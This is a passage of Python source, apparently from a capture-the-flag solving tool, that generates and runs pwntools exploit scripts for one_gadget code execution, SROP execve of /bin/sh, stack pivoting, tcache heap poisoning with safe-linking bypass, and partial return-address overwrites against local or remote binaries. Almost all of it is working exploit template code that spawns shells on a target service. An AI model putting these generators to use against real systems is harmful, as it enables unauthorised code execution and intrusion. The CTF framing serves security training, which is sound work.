        f'    libc.address = leak - libc.sym["puts"]\n'
        f'    log.success(f"libc @ {{hex(libc.address)}}")\n'
        f'    leak2 = u64(io.recvline().strip().ljust(8, b"\\\\x00"))\n'
        f"    if leak2 - libc.sym[SECOND_FN] != libc.address:\n"
        f'        log.warning("second leak contradicts the first - wrong libc build?")\n\n'
        f"def stage2_one_gadget(io):\n"
        f"    if not ONE_GADGET_OFFSETS:\n"
        f'        raise SystemExit("paste the one_gadget output offsets into ONE_GADGET_OFFSETS first")\n'
        f'    payload  = b"A" * OFFSET\n'
        f"    payload += p64(libc.address + ONE_GADGET_OFFSETS[0])\n"
        f"    # if the gadget hits its constraint checks but no shell: the movaps/stack\n"
        f"    # alignment bites - pad with one bare ret before the gadget address\n"
        f'    io.sendlineafter(b"> ", payload)\n\n'
        f"def exploit():\n"
        f"    io = conn()\n"
        f"    stage1_leak(io)\n"
        f"    stage2_one_gadget(io)\n"
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


def _srop_chain(path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None) -> str:
    reg = (
        {"acc": "rax", "arg1": "rdi", "arg2": "rsi", "arg3": "rdx", "pc": "rip"}
        if bits == 64
        else {"acc": "eax", "arg1": "ebx", "arg2": "ecx", "arg3": "edx", "pc": "eip"}
    )
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f"context.bits  = {bits}\n"
        f'context.log_level = "info"\n\n'
        f"rop = ROP(elf)\n"
        f"try:\n"
        f'    SYSCALL = rop.find_gadget(["syscall", "ret"])[0]\n'
        f"except (IndexError, TypeError):\n"
        f'    raise SystemExit("syscall; ret gadget not found - supply SYSCALL manually")\n'
        f"{_offset_line(overflow_offset)}\n"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def exploit():\n"
        f"    io = conn()\n"
        f'    bin_sh = next(elf.search(b"/bin/sh\\\\x00"), None) or 0x0  # a writable "/bin/sh" - pivot to your own buffer if absent\n\n'
        f"    frame = SigreturnFrame(arch=context.arch)\n"
        f"    frame.{reg['acc']} = constants.SYS_execve\n"
        f"    frame.{reg['arg1']} = bin_sh\n"
        f"    frame.{reg['arg2']} = 0\n"
        f"    frame.{reg['arg3']} = 0\n"
        f"    frame.{reg['pc']} = SYSCALL\n\n"
        f"    # the kernel requires rax == SYS_rt_sigreturn (15) at the moment `syscall` runs; either land here\n"
        f"    # where eax is already 15 from a prior syscall wrapper, or chain a `pop rax; ret` gadget first\n"
        f'    payload  = b"A" * OFFSET\n'
        f"    payload += pack(SYSCALL)  # context.bits-aware: p32 on 32-bit targets, p64 on 64-bit\n"
        f"    payload += bytes(frame)\n"
        f'    io.sendlineafter(b"> ", payload)\n'
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


def _stack_pivot(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"{_offset_line(overflow_offset)}"
        f"# staging area: a writable address you can read a blob into first (bss with a\n"
        f"# read-into primitive, or a leaked stack address). STAGE_NAME bytes stay free at\n"
        f"# the head of the blob so a leave-based pivot can still pop a return address off\n"
        f"# the top of the moved stack.\n"
        f"STAGE_NAME = 0x40\n"
        f"STAGE_BLOB = 0x100\n"
        f"STAGING = 0x0  # writable address - the ROP chain lives at STAGING + STAGE_NAME\n"
        f"# pivot gadgets, tried in mode order below; POP_RAX feeds the xchg mode\n"
        f"PIVOT = {{\n"
        f'    "leave": 0x0,  # leave; ret - rsp follows our overwritten saved rbp\n'
        f'    "pop_rsp": 0x0,  # pop rsp; ret - direct stack pointer load\n'
        f'    "xchg": 0x0,  # xchg rsp, rax; ret (or mov rsp, rax variants)\n'
        f"}}\n"
        f"POP_RAX = 0x0  # pop rax; ret - loads the staging address for the xchg mode\n\n"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def chain():\n"
        f'    rop = b"flag"  # placeholder - the real ROP chain that runs once rsp lands here\n'
        f'    blob = (b"B" * STAGE_NAME + rop).ljust(STAGE_BLOB - 8, b"C")\n'
        f"    return blob\n\n"
        f"def stub(mode):\n"
        f'    pad = b"A" * OFFSET\n'
        f"    chain_addr = STAGING + STAGE_NAME\n"
        f'    if mode == "leave":\n'
        f"        return pad + p64(chain_addr - 8) + p64(PIVOT[mode])\n"
        f'    if mode == "pop_rsp":\n'
        f"        return pad + p64(0) + p64(PIVOT[mode]) + p64(chain_addr)\n"
        f"    return pad + p64(0) + p64(POP_RAX) + p64(chain_addr) + p64(PIVOT[mode])\n\n"
        f"def exploit():\n"
        f"    for mode in PIVOT:\n"
        f"        io = conn()\n"
        f'        io.sendlineafter(b"> ", chain())  # stage 1: the blob is read into STAGING\n'
        f'        io.sendlineafter(b"> ", stub(mode))  # stage 2: the pivot stub itself\n'
        f"        out = io.recvall(timeout=5)\n"
        f"        io.close()\n"
        f'        if b"flag" in out.lower():\n'
        f'            log.success(f"{{mode}} pivot landed")\n'
        f"            print(out.decode(errors='replace'))\n"
        f"            return\n"
        f'    log.warning("no mode landed - fill PIVOT/POP_RAX/STAGING and confirm the blob read reached STAGING")\n\n'
        f"exploit()\n"
    )


def _heap_menu_tcache(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"# menu choices - adjust to the challenge's prompt order\n"
        f'MENU_ALLOC = b"1"\n'
        f'MENU_FREE = b"2"\n'
        f'MENU_EDIT = b"3"\n'
        f'MENU_PRINT = b"4"\n'
        f"SIZE = 0x40  # allocation size - the tcache bin for this size is the poison target\n"
        f"TARGET = 0x0  # address to win with - a GOT entry, __free_hook, or win()\n"
        f"VALUE = 0x0  # value written at TARGET - the win address or a one_gadget\n"
        f"LEAKED_HEAP = 0x0  # a chunk address from the print option; 0 falls back to the raw fd\n\n"
        f"# safe-linking (glibc >= 2.32): a freed chunk stores fd mangled as\n"
        f"# (chunk_addr >> 12) ^ fd, so the poison value must be mangled the same way;\n"
        f"# older glibc takes the raw fd. Both variants are tried below.\n"
        f"def fd_variants():\n"
        f"    if LEAKED_HEAP:\n"
        f"        return [(LEAKED_HEAP >> 12) ^ TARGET, TARGET]\n"
        f"    return [TARGET]\n\n"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def alloc(io, idx, data=b'AAAA'):\n"
        f'    io.sendlineafter(b"> ", MENU_ALLOC)\n'
        f'    io.sendlineafter(b"> ", str(idx).encode())\n'
        f'    io.sendlineafter(b"> ", data)\n\n'
        f"def free(io, idx):\n"
        f'    io.sendlineafter(b"> ", MENU_FREE)\n'
        f'    io.sendlineafter(b"> ", str(idx).encode())\n\n'
        f"def edit(io, idx, data):\n"
        f'    io.sendlineafter(b"> ", MENU_EDIT)\n'
        f'    io.sendlineafter(b"> ", str(idx).encode())\n'
        f'    io.sendlineafter(b"> ", data)\n\n'
        f"def print_note(io, idx):\n"
        f'    io.sendlineafter(b"> ", MENU_PRINT)\n'
        f'    io.sendlineafter(b"> ", str(idx).encode())\n'
        f"    return io.recvline()\n\n"
        f"def probe_menu(io):\n"
        f"    # H-MENU-FAIL idiom: alloc + print must echo the marker back, otherwise the\n"
        f"    # menu map above is wrong and every later step is fiction.\n"
        f'    alloc(io, 0, b"HEAPFAIL")\n'
        f"    echo = print_note(io, 0)\n"
        f'    if b"HEAPFAIL" not in echo:\n'
        f'        raise SystemExit("menu probe failed: alloc+print did not echo the marker - fix the menu map first")\n\n'
        f"def exploit():\n"
        f"    io = conn()\n"
        f"    probe_menu(io)\n"
        f"    # tcache plan: alloc two, free both, poison the freed fd via the edit\n"
        f"    # primitive, alloc twice to land a chunk at TARGET, and the next hijacked\n"
        f"    # call (free/puts/printf on that slot) fires VALUE.\n"
        f'    alloc(io, 0, b"AAAA")\n'
        f'    alloc(io, 1, b"BBBB")\n'
        f"    free(io, 0)\n"
        f"    free(io, 1)\n"
        f"    for fd in fd_variants():\n"
        f"        edit(io, 1, p64(fd))\n"
        f"        alloc(io, 2)\n"
        f"        alloc(io, 3, p64(VALUE))\n"
        f"        out = io.recvrepeat(2)\n"
        f'        if b"flag" in out.lower():\n'
        f'            log.success("tcache poison landed")\n'
        f"            print(out.decode(errors='replace'))\n"
        f"            return\n"
        f'    log.warning("poison did not land - check TARGET/VALUE and the safe-linking variant")\n\n'
        f"exploit()\n"
    )


def _partial_overwrite(
    path: str, bits: int, arch: str, pop_rdi: int | None = None, overflow_offset: int | None = None
) -> str:
    return (
        f"{_common(path)}"
        f"from pwn import *\n\n"
        f"elf = context.binary = ELF(BINARY, checksec=False)\n"
        f'context.log_level = "info"\n\n'
        f"{_offset_line(overflow_offset)}"
        f"# tiny overflow: only 1-2 bytes past the saved-RIP boundary are controllable,\n"
        f"# so patch the low bytes of the saved return address instead of replacing it.\n"
        f"# PIE keeps the page-aligned low 12 bits stable across runs, so partial writes\n"
        f"# defeat ASLR without any leak. N_BYTES = 2 buys more target bits but needs a\n"
        f"# byte that survives the copy (no newline/NUL truncation).\n"
        f'RETURN_TO = elf.symbols.get("win") or elf.symbols.get("flag") or 0\n'
        f'assert RETURN_TO, "no win()/flag symbol - partial overwrite needs an in-image target"\n'
        f"N_BYTES = 1  # how many low bytes of the saved RIP we can overwrite (1 or 2)\n\n"
        f"def conn():\n"
        f"    return remote(TARGET_HOST, TARGET_PORT) if args.REMOTE else process(elf.path)\n\n"
        f"def exploit():\n"
        f"    io = conn()\n"
        f'    payload  = b"A" * OFFSET\n'
        f"    payload += p64(RETURN_TO)[:N_BYTES]  # low bytes only - the rest of the original address survives\n"
        f'    io.sendlineafter(b"> ", payload)\n'
        f"    if sys.stdin.isatty():\n"
        f"        io.interactive()\n"
        f"    else:\n"
        f"        print(io.recvall(timeout=5).decode(errors='replace'))\n"
        f"        io.close()\n\n"
        f"exploit()\n"
    )


_REMOTE_SOLVER_IDS = {
    "got_overwrite",
    "heap_menu_tcache",
    "one_gadget_rce",
    "partial_overwrite",
    "ret2csu_chain",
    "ret2libc",
    "shellcode_exploit",
    "srop_chain",
    "stack_pivot",
}

# solvers whose generated script can bake a recovered format-string offset
_FMT_OFFSET_SOLVER_IDS = {"format_string_exploit", "got_overwrite"}


def _remote_target_header(host: str | None, port: int | None) -> str:
    baked_host = host or "target"
    baked_port = 1337 if port is None else port
    return (
        "import os\n"
        "import sys\n"
        "\n"
        f"TARGET_HOST = {baked_host!r}\n"
        f"TARGET_PORT = {baked_port}\n"
        '_env_host = os.environ.get("TARGET_HOST")\n'
        '_env_port = os.environ.get("TARGET_PORT")\n'
        "if _env_host:\n"
        "    TARGET_HOST = _env_host\n"
        "if _env_port:\n"
        "    TARGET_PORT = int(_env_port)\n"
        '_pos = [a for a in sys.argv[1:] if "=" not in a and not a.isupper()]\n'
        "if len(_pos) == 2 and _pos[1].isdigit():\n"
        "    TARGET_HOST = _pos[0]\n"
        "    TARGET_PORT = int(_pos[1])\n"
        "del _env_host, _env_port, _pos\n"
        "\n"
    )


SOLVER_GENERATORS = {
    "angr_find_flag": _angr_find,
    "triton_solve_flag": _triton_solve_flag,
    "unicorn_emulate_func": _unicorn_emulate_func,
    "z3_constraint_solve": _z3_constraint,
    "static_string_reconstruct": _static_reconstruct,
    "overflow_exploit": _overflow_exploit,
    "rop_execve_chain": _rop_execve,
    "format_string_exploit": _format_string,
    "ret2libc": _ret2libc,
    "shellcode_exploit": _shellcode_exploit,
    "ret2csu_chain": _ret2csu,
    "got_overwrite": _got_overwrite,
    "one_gadget_rce": _one_gadget_rce,
    "srop_chain": _srop_chain,
    "stack_pivot": _stack_pivot,
    "heap_menu_tcache": _heap_menu_tcache,
    "partial_overwrite": _partial_overwrite,
}


def generate_solver(
    solver_type: str,
    path: str,
    arch: str,
    bits: int,
    *,
    pop_rdi: int | None = None,
    overflow_offset: int | None = None,
    companions: dict[str, str] | None = None,
    host: str | None = None,
    port: int | None = None,
    fmt_offset: int | None = None,
) -> str:
    gen = SOLVER_GENERATORS.get(solver_type)
    if gen is None:
        raise ValueError(f"Unknown solver type: {solver_type}")
    if os.path.exists(path):
        path = str(Path(path).resolve())
    if solver_type in _FMT_OFFSET_SOLVER_IDS:
        code = gen(path, bits, arch, pop_rdi, overflow_offset, fmt_offset)
    else:
        code = gen(path, bits, arch, pop_rdi, overflow_offset)
    if solver_type in _REMOTE_SOLVER_IDS:
        code = _remote_target_header(host, port) + code
    flag_header = flagfmt.solver_constants()
    if flag_header:
        code = flag_header + code
    if companions:
        translated = {label: (str(Path(p).resolve()) if os.path.exists(p) else p) for label, p in companions.items()}
        code = f"COMPANIONS = {translated!r}  # label -> path; read via COMPANIONS['label']\n" + code
    return code


def get_solver_list() -> list:
    return SOLVER_LIST


def execute_solver(code: str, *, host: str | None = None, port: int | None = None) -> dict:
    if not code.strip():
        return {"stdout": "", "stderr": "No code provided", "returncode": -1}

    env = None
    if host is not None or port is not None:
        env = {}
        if host is not None:
            env["TARGET_HOST"] = host
        if port is not None:
            env["TARGET_PORT"] = str(port)

    try:
        r = run_script(code, timeout=SOLVER_TIMEOUT, env=env)
    except Exception as e:
        return {"stdout": "", "stderr": str(e), "returncode": -1}

    if r.timed_out:
        return {
            "stdout": "",
            "stderr": f"Execution timed out after {SOLVER_TIMEOUT} seconds",
            "returncode": -1,
        }
    if not r.runnable:
        return {"stdout": "", "stderr": r.stderr.decode("utf-8", "replace"), "returncode": -1}
    return {
        "stdout": r.stdout.decode("utf-8", "replace"),
        "stderr": r.stderr.decode("utf-8", "replace"),
        "returncode": r.returncode,
    }
